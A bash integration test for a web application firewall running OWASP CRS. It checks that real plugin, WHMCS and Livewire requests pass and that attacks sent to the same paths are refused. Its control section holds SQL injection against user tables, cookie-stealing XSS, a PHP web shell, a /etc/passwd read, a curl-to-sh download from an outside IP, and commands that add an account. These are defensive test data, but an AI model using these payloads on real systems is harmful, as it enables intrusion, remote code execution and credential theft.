#!/usr/bin/env bash
# SERV-223 / 249 / 252 / 263 (major): genuine requests pass the WAF in Blocking
# mode, and the same paths still refuse attacks.
#
# Prod, 29 Dec 2026, Blocking mode: OWASP CRS refused a cache plugin's PURGE
# from the server itself (911100), ServerScrub's own licence check (930120)
# and a real Contact Form 7 message (941160 + 932380); 7 days of Watching had
# Elementor's global-classes PUT and WHMCS client-area requests on the refusal
# list too, and on 30 Dec a Filament (Livewire) invoice form was refused 11
# times (SERV-272). The shipped exceptions (WAFAppExceptions, 30180-30187) each name a
# method, a path and the contributing rules. Here every genuine request must
# be answered 200 by PHP, and SQL injection, PHP code and <script> sent to the
# same paths -- and the genuine payloads sent to another path -- must be 403.
#
#   SG_DISCOVER=1  print the CRS rule ids (and fields) each request fires; no checks
#
# Runs in the systemd test image (docker/tiers/waf-genuine-requests.sh).
set -euo pipefail
pass=0; fail=0
check() { if eval "$2"; then pass=$((pass + 1)); echo "ok   $1"; else fail=$((fail + 1)); echo "FAIL $1"; fi; }

dnf -y -q install httpd mod_security php php-fpm rsync >/dev/null 2>&1
dnf -y -q remove mod_security_crs >/dev/null 2>&1 || true
# The applications behind the WAF answer "reached", so a 200 also proves the
# request got to PHP.
mk() { install -d "$(dirname "$1")"; printf '<?php echo "reached ", $_SERVER["REQUEST_METHOD"], "\\n";' > "$1"; }
for f in /var/www/html/index.php /var/www/html/wp-admin/admin-ajax.php /var/www/html/modules/servers/licensing/verify.php \
         /var/www/html/clientarea.php /var/www/html/clientarea/index.php /var/www/html/clientarea/submitticket.php \
         /var/www/html/clientarea/viewticket.php /var/www/html/contact/index.php /var/www/html/other.php; do mk "$f"; done
cat > /etc/httpd/conf.d/zz-test-routes.conf <<'EOF'
<Directory /var/www/html>
  AllowOverride None
  RewriteEngine On
  RewriteCond %{REQUEST_FILENAME} !-f
  RewriteRule ^ /index.php [L]
</Directory>
EOF
systemctl start php-fpm httpd

rm -rf /root/sg && cp -a /opt/serverscrub-src /root/sg && rm -rf /root/sg/python /root/sg/php /root/sg/database
cd /root/sg
bash install.sh --mode standalone --admin-user owner --admin-pass 'Probe-pass-123' \
     --no-rootkit-tools --no-csf </dev/null >/root/install.log 2>&1 || tail -20 /root/install.log
sgphp() { (cd /usr/local/serverscrub && php -r 'define("SG_API", 1); require "backend/config/mode.php";
    foreach (glob("backend/lib/*.php") as $f) { require_once $f; } '"$1" "${@:2}"); }
out=$(sgphp '$r = WAFInstaller::install(); echo ($r["success"] ?? false) ? "ok" : ("error: " . ($r["error"] ?? "?"));' 2>&1 | tail -1)
check "the WAF installs: $out" "[[ \$out == ok ]]"
sgphp 'WAFInstaller::setMode("on");' >/dev/null 2>&1 || true
systemctl restart httpd; sleep 2
check "the WAF is in Blocking mode" "grep -qi '^ *SecRuleEngine On\$' /etc/serverscrub/waf/serverscrub-waf.conf"
check "the shipped exceptions are in the config (30180-30187)" \
  "[[ \$(grep -c '\"id:3018[0-7],' /etc/serverscrub/waf/serverscrub-waf.conf) == 8 ]]"
check "and the WAF refuses an attack, so a pass below is not a WAF that is off" \
  "[[ \$(curl -s -o /dev/null -w '%{http_code}' 'http://127.0.0.1/?+config-create+/tmp/x.php') == 403 ]]"

# The server's own (non-loopback) address, as WAFScanBlock::serverAddresses() reads it.
SELF=$(awk '/32 host LOCAL/ && p !~ /127\./ {print p} {p=$2}' /proc/net/fib_trie 2>/dev/null | head -1 || true)
[[ -n $SELF ]] || SELF=$(hostname -i 2>/dev/null | awk '{print $1}' || true)
echo "info: the server's own address here: ${SELF:-none}"
check "the server's own address is in the PURGE rule" "grep -q '@ipMatch 127.0.0.1,::1,[^\"]*$SELF' /etc/serverscrub/waf/serverscrub-waf.conf"

UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
CK='wordpress_logged_in_5c3b8f0e1a2d4c6b9e7f=admin%7C1766400000%7CZx9QkLmNoPqRsTuVwXyZ0123456789abcdef%7C9b1e0c3a5f7d2e4b6a8c0e1f3a5b7c9d'
B=(-H "User-Agent: $UA" -H 'Accept-Language: en-CA,en;q=0.9' -H 'Origin: https://example.test')
code=""; ids=""
# send NAME METHOD URL [curl args...] -> $code, $ids (every rule id logged)
send() {
  local name=$1 method=$2 url=$3; shift 3
  : > /var/log/httpd/error_log
  code=$(curl -s -m 60 -o /tmp/resp -w '%{http_code}' -X "$method" -H 'Host: example.test' -H 'Expect:' "$@" "$url" || echo TIMEOUT)
  if [[ $code == 200 ]] && ! grep -q '^reached' /tmp/resp; then code="200-not-php"; fi
  ids=$( { grep -ao 'id "[0-9]*"' /var/log/httpd/error_log || true; } | { grep -o '[0-9]*' || true; } | sort -un | tr '\n' ' ')
  if [[ -n ${SG_DISCOVER:-} ]]; then
    echo "DISCOVER $name: $code [$ids] $( { grep -ao 'found within [A-Z_]*:[^ "]*' /var/log/httpd/error_log || true; } | sort -u | tr '\n' ' ' | cut -c1-200)"
  fi
  return 0
}
G=/tmp/genuine.txt; : > "$G"
genuine() { send "$@"; echo "$1|$code|$ids" >> "$G"; }

MSG='<p>Hi, I saw your <a href="https://example.org/pricing?plan=pro&ref=site">pricing page</a> &amp; would like a quote for 3 sites.</p> Call me at (416) 555-0101 or see https://www.example.org/about-us/ - thanks!'
# Visitor text that CRS 941160 scores on any other path (measured here).
M941A='Q: can you <set> up email for us? Our <form> on /contact is blank.'
M941B='Hi & thanks; copy of invoice please <- form above failed'
# A customer pasting a path into a WHMCS ticket: 930120 anywhere else.
TICKET="Hi, since this morning my site shows 'Error establishing a database connection'. I ran: wp plugin list --status=active and it said nothing. Can you check /home/dana/public_html/wp-config.php? Thanks"
EL='{"items":{"g-4f1a2b3":{"id":"g-4f1a2b3","type":"class","label":"cta-button","variants":[{"meta":{"breakpoint":"desktop","state":null},"props":{"color":{"$$type":"color","value":"#ffffff"},"background":{"$$type":"background","value":{"color":{"$$type":"color","value":"#1e73be"}}},"padding":{"$$type":"dimensions","value":{"top":{"$$type":"size","value":{"size":12,"unit":"px"}}}},"font-family":{"$$type":"string","value":"Roboto, sans-serif"}}},{"meta":{"breakpoint":"desktop","state":"hover"},"props":{"background":{"$$type":"background","value":{"color":{"$$type":"color","value":"#155a96"}}}}}]}},"order":["g-4f1a2b3"],"changes":{"added":[],"deleted":[],"modified":["g-4f1a2b3"],"order":false}}'
# SERV-272: Filament's create-invoice form, as Livewire 2 and Livewire 3 post it.
NOTES='<p>Website setup &amp; copy editing for March; <a href=\"https://example.org/brief?id=7&amp;v=2\" target=\"_blank\">brief here</a>.</p><p>Net 30 - start date Monday. Call (416) 555-0101 &amp; ask for accounts.</p><p><img src=\"https://example.org/logo.png\" alt=\"logo\" width=\"120\"></p><ul><li>Hosting &amp; domain renewal (1 yr)</li><li>Copy of last invoice attached</li></ul>'
LW2='{"fingerprint":{"id":"Xy12AbCdEf","name":"app.filament.resources.invoice-resource.pages.create-invoice","locale":"en","path":"admin/invoices/create","method":"GET","v":"acj"},"serverMemo":{"children":[],"errors":[],"htmlHash":"3f9a1c2e","data":{"data":{"number":"INV-2026-0142","customer_id":"17","notes":"'"$NOTES"'","items":[{"description":"Hosting & domain renewal (1 yr)","qty":"1","price":"120.00"}]}},"dataMeta":[],"checksum":"9c1e5b7a2d4f6e8c0a1b3d5f7e9c1a3b5d7f9e1c3a5b7d9f1e3c5a7b9d1f3e5c"},"updates":[{"type":"syncInput","payload":{"id":"k3j","name":"data.notes","value":"'"$NOTES"'"}},{"type":"callMethod","payload":{"id":"p9q","method":"create","params":[]}}]}'
SNAP=$(printf '%s' '{"data":{"data":[{"number":"INV-2026-0142","notes":"'"$NOTES"'"},{"s":"arr"}]},"memo":{"id":"Xy12AbCdEf","name":"app.filament.resources.invoice-resource.pages.create-invoice","path":"admin/invoices/create","method":"GET","children":[],"scripts":[],"assets":[],"errors":[],"locale":"en"},"checksum":"9c1e5b7a"}' | sed 's/\\/\\\\/g; s/"/\\"/g')
LW3='{"_token":"Zk3x9QmN2pLr8sTv4wYb6cDe1fGh5jKl7oPq0uIa","components":[{"snapshot":"'"$SNAP"'","updates":{"data.notes":"'"$NOTES"'"},"calls":[{"path":"","method":"create","params":[]}]}]}'
lw() { send "$1" POST "http://127.0.0.1${3:-/livewire/message/app.filament.resources.invoice-resource.pages.create-invoice}" "${B[@]}" \
  -H "Cookie: $CK" -H 'X-Livewire: true' -H 'X-CSRF-TOKEN: Zk3x9QmN2pLr8sTv4wYb6cDe1fGh5jKl7oPq0uIa' \
  -H 'Content-Type: application/json' -H 'Accept: text/html, application/xhtml+xml' --data-binary "$2"; }
LIC=(-H 'User-Agent: ServerScrub/4.43.2' --data-urlencode 'licensekey=SS-TEST-0000-1111' --data-urlencode 'domain=host.example.test'
     --data-urlencode "ip=$SELF" --data-urlencode 'dir=/usr/local/serverscrub' --data-urlencode 'version=4.43.2'
     --data-urlencode 'check_token=17670000004f9a1c2e7b')
cf7() { send "$1" POST "http://127.0.0.1${3:-/wp-json/contact-form-7/v1/contact-forms/123/feedback}" "${B[@]}" \
  --form-string _wpcf7=123 --form-string _wpcf7_version=5.9.8 --form-string _wpcf7_locale=en_US \
  --form-string _wpcf7_unit_tag=wpcf7-f123-p45-o1 --form-string _wpcf7_container_post=45 \
  --form-string "your-name=Dana O'Neil" --form-string 'your-email=dana@example.org' \
  --form-string 'your-subject=Quote request: 3 sites' --form-string "your-message=$2"; }
el() { send "$1" PUT "http://127.0.0.1/wp-json/elementor/v1/global-classes?context=preview" "${B[@]}" -H "Cookie: $CK" \
  -H 'X-WP-Nonce: 3f2a9b8c7d' -H 'Content-Type: application/json' --data-binary "$2"; }
ticket() { send "$1" POST "http://127.0.0.1${4:-/clientarea/submitticket.php}?step=3" "${B[@]}" --data-urlencode 'token=8d2f0a1b9c' \
  --data-urlencode "subject=$2" --data-urlencode "message=$3" --data-urlencode 'deptid=1' --data-urlencode 'urgency=Medium'; }

# ── genuine requests ───────────────────────────────────────────────────────
# SERV-252: the licence check, the fields License.php sends.
genuine licence POST "http://127.0.0.1/modules/servers/licensing/verify.php" "${LIC[@]}"
# SERV-249: a cache plugin's PURGE from the server itself: direct, and through
# a local proxy that appended the server's address.
genuine purge-direct PURGE "http://$SELF/blog/" -H 'User-Agent: EPC/v2.2.2'
genuine purge-via-proxy PURGE "http://127.0.0.1/blog/" -H 'User-Agent: EPC/v2.2.2' -H "X-Forwarded-For: $SELF"
genuine get-after-purge GET "http://127.0.0.1/blog/" "${B[@]}"
# SERV-263: Contact Form 7, as its fetch() sends it.
cf7 cf7 "$MSG"; echo "cf7|$code|$ids" >> "$G"
cf7 cf7-941-a "$M941A"; echo "cf7-941-a|$code|$ids" >> "$G"
cf7 cf7-941-b "$M941B"; echo "cf7-941-b|$code|$ids" >> "$G"
# SERV-263 d): the other form plugins, with HTML and a link; none needs an exception.
genuine wpforms POST "http://127.0.0.1/wp-admin/admin-ajax.php" "${B[@]}" -H "Cookie: $CK" \
  --form-string 'wpforms[fields][0][first]=Dana' --form-string "wpforms[fields][0][last]=O'Neil" \
  --form-string 'wpforms[fields][1]=dana@example.org' --form-string "wpforms[fields][2]=$MSG" \
  --form-string 'wpforms[id]=12' --form-string 'wpforms[author]=1' --form-string 'wpforms[post_id]=45' \
  --form-string 'wpforms[submit]=wpforms-submit' --form-string 'wpforms[token]=8a3b1d0e5f' --form-string 'page_title=Contact' \
  --form-string 'page_url=https://example.test/contact/' --form-string 'page_id=45' --form-string 'action=wpforms_submit'
genuine gravity POST "http://127.0.0.1/contact/" "${B[@]}" \
  --form-string 'input_1.3=Dana' --form-string "input_1.6=O'Neil" --form-string 'input_2=dana@example.org' \
  --form-string "input_3=$MSG" --form-string 'is_submit_1=1' --form-string 'gform_submit=1' --form-string 'gform_unique_id=' \
  --form-string 'state_1=WyJbXSIsIjZjYjBlNjEwYzE3ZWU3ZjFiZDYxZTM0OWQ0YzQ1ZmQ3Il0=' \
  --form-string 'gform_target_page_number_1=0' --form-string 'gform_source_page_number_1=1' --form-string 'gform_field_values='
genuine elementor-pro-form POST "http://127.0.0.1/wp-admin/admin-ajax.php" "${B[@]}" -H 'X-Requested-With: XMLHttpRequest' \
  --form-string 'post_id=45' --form-string 'form_id=6b1f2c3' --form-string 'referer_title=Contact' --form-string 'queried_id=45' \
  --form-string "form_fields[name]=Dana O'Neil" --form-string 'form_fields[email]=dana@example.org' \
  --form-string "form_fields[message]=$MSG" --form-string 'action=elementor_pro_forms_send_form' \
  --form-string 'referrer=https://example.test/contact/'
# SERV-223: Elementor's global classes, the shape of its REST route's schema.
el el-global-classes "$EL"; echo "el-global-classes|$code|$ids" >> "$G"
# SERV-272: Livewire / Filament component updates.
lw livewire2 "$LW2"; echo "livewire2|$code|$ids" >> "$G"
lw livewire3 "$LW3" /livewire/update; echo "livewire3|$code|$ids" >> "$G"
# SERV-223: WHMCS client area.
genuine whmcs-kb GET "http://127.0.0.1/clientarea/index.php?rp=/knowledgebase/12/How-to-set-up-email-on-iPhone-or-Android.html" "${B[@]}"
genuine whmcs-kb-search POST "http://127.0.0.1/clientarea/index.php?rp=/knowledgebase/search" "${B[@]}" \
  --data-urlencode 'search=how do I point my domain (DNS) to cPanel?' --data-urlencode 'token=8d2f0a1b9c'
genuine whmcs-details POST "http://127.0.0.1/clientarea.php?action=details" "${B[@]}" --data-urlencode 'token=8d2f0a1b9c' \
  --data-urlencode 'save=true' --data-urlencode 'firstname=Dana' --data-urlencode "lastname=O'Neil" \
  --data-urlencode "companyname=O'Neil & Sons (Plumbing) Ltd." --data-urlencode 'email=dana@example.org' \
  --data-urlencode 'address1=12 King St. W, Suite #400' --data-urlencode 'city=Toronto' --data-urlencode 'state=ON' \
  --data-urlencode 'postcode=M5H 1A1' --data-urlencode 'country=CA' --data-urlencode 'phonenumber=+1.4165550101'
ticket whmcs-ticket 'Site down after update?' "$TICKET"; echo "whmcs-ticket|$code|$ids" >> "$G"
genuine whmcs-reply POST "http://127.0.0.1/clientarea/viewticket.php?tid=123456&c=AbCd1234" "${B[@]}" \
  --data-urlencode 'token=8d2f0a1b9c' --data-urlencode "replymessage=$TICKET" --data-urlencode 'postreply=1'
# SERV-223: ordinary admin-ajax POSTs.
genuine ajax-heartbeat POST "http://127.0.0.1/wp-admin/admin-ajax.php" "${B[@]}" -H "Cookie: $CK" \
  --data-urlencode 'data[wp-refresh-post-lock][post_id]=42' --data-urlencode 'data[wp-refresh-post-lock][lock]=1766400000:1' \
  --data-urlencode 'interval=60' --data-urlencode '_nonce=1a2b3c4d5e' --data-urlencode 'action=heartbeat' \
  --data-urlencode 'screen_id=page' --data-urlencode 'has_focus=true'
genuine wc-fragments POST "http://127.0.0.1/?wc-ajax=get_refreshed_fragments" "${B[@]}" --data-urlencode 'time=1766400000123'

if [[ -z ${SG_DISCOVER:-} ]]; then
  while IFS='|' read -r n c i; do check "[on] genuine $n passes: $c [$i]" "[[ '$c' == 200 ]]"; done < "$G"
fi

# ── controls: the same paths still refuse attacks ──────────────────────────
SQLI="1' UNION SELECT user_login,user_pass FROM wp_users-- -"
XSS='<script>alert(document.cookie)</script>'
SHELL='<?php system($_GET["c"]); ?>'
refused() { [[ -n ${SG_DISCOVER:-} ]] && return 0; check "[on] control: $1: $code [$ids]" "[[ '$code' == 403 ]]"; }
for p in "$SQLI" "$XSS" "$SHELL"; do
  k=${p:0:10}
  send c POST "http://127.0.0.1/modules/servers/licensing/verify.php" -H 'User-Agent: ServerScrub/4.43.2' \
    --data-urlencode "licensekey=$p" --data-urlencode 'dir=/usr/local/serverscrub'
  refused "licence path, $k..."
  cf7 c "$p"; refused "CF7 path, $k..."
  pe=${p//\"/\\\"}; el c "${EL/Roboto, sans-serif/$pe}"; refused "Elementor global classes, $k... in a value"
  ticket c 'Help' "$p"; refused "WHMCS ticket message, $k..."
  send c POST "http://127.0.0.1/clientarea/viewticket.php?tid=1" "${B[@]}" --data-urlencode "replymessage=$p"
  refused "WHMCS ticket reply, $k..."
  send c POST "http://127.0.0.1/clientarea.php?action=details" "${B[@]}" --data-urlencode "companyname=$p"
  refused "WHMCS client area form, $k..."
done
send c GET "http://127.0.0.1/clientarea/index.php?rp=/knowledgebase/12/x&id=1%27%20UNION%20SELECT%20password%20FROM%20tblclients--%20-" "${B[@]}"
refused "SQL injection on the WHMCS knowledgebase path"
# SERV-272: attacks in a Livewire request: in its fields, beside them, in the URL.
for p in "$SQLI" "$XSS" "$SHELL" '<img src=x onerror=alert(1)>' '; cat /etc/passwd' '$(curl -s http://203.0.113.9/x | sh)'; do
  pe=${p//\"/\\\"}; k=${p:0:10}
  lw c "${LW2/Website setup/$pe}"; refused "Livewire 2 field with $k..."
  lw c "${LW3/\"calls\"/\"x\":\"$pe\",\"calls\"}" /livewire/update; refused "Livewire 3, a field beside Livewire's own, $k..."
done
for p in "$XSS" '<img src=x onerror=alert(1)>' '| net user hacker P4ss /add' '& copy c:\windows\win.ini x'; do
  lw c "$LW3" "/livewire/update?q=$(php -r 'echo rawurlencode($argv[1]);' -- "$p")"; refused "the Livewire 3 body with ${p:0:10}... in the query string (no exception then)"
done
lw c "$LW2" /other.php; refused "the Livewire 2 body on another path"
lw c "$LW3" /livewire/updates; refused "the Livewire 3 body on a near-miss path"
# The genuine payloads, on a path with no exception.
cf7 c "$M941A" /other.php; refused "the CF7 message on another path (941160 still applies there)"
cf7 c "$M941B" /other.php; refused "the second CF7 message on another path"
ticket c 'Site down' "$TICKET" /other.php; refused "the WHMCS ticket text on another path (930120 still applies there)"
ticket c '/etc/passwd' 'see subject'; refused "a file path in the ticket SUBJECT: only the message field is excused"
send c PUT "http://127.0.0.1/wp-json/wp/v2/posts/1" "${B[@]}" -H 'Content-Type: application/json' --data-binary "$EL"
refused "the Elementor body as a PUT to another REST route"
# SERV-249: PURGE through the proxy for an outside client is refused, however it is dressed.
send c PURGE "http://127.0.0.1/blog/" -H 'User-Agent: EPC/v2.2.2' -H 'X-Forwarded-For: 203.0.113.9'
refused "PURGE through a local proxy for an outside client"
send c PURGE "http://127.0.0.1/blog/" -H 'User-Agent: EPC/v2.2.2' -H "X-Forwarded-For: $SELF, 203.0.113.9"
refused "the same, with the server's address put first by the client"
send c PURGE "http://127.0.0.1/blog/" -H 'User-Agent: EPC/v2.2.2' -H "X-Forwarded-For: $SELF" -H 'X-Forwarded-For: 203.0.113.9'
refused "the same, as two X-Forwarded-For headers"
send c PURGE "http://127.0.0.1/blog/?x=$(printf %s "$SQLI" | sed 's/ /%20/g')" -H 'User-Agent: EPC/v2.2.2'
refused "a local PURGE carrying SQL injection"
[[ -n ${SG_DISCOVER:-} ]] && { echo "WAFGENUINE discover"; exit 0; }
echo "WAFGENUINE pass $pass fail $fail"
[[ $fail -eq 0 ]]
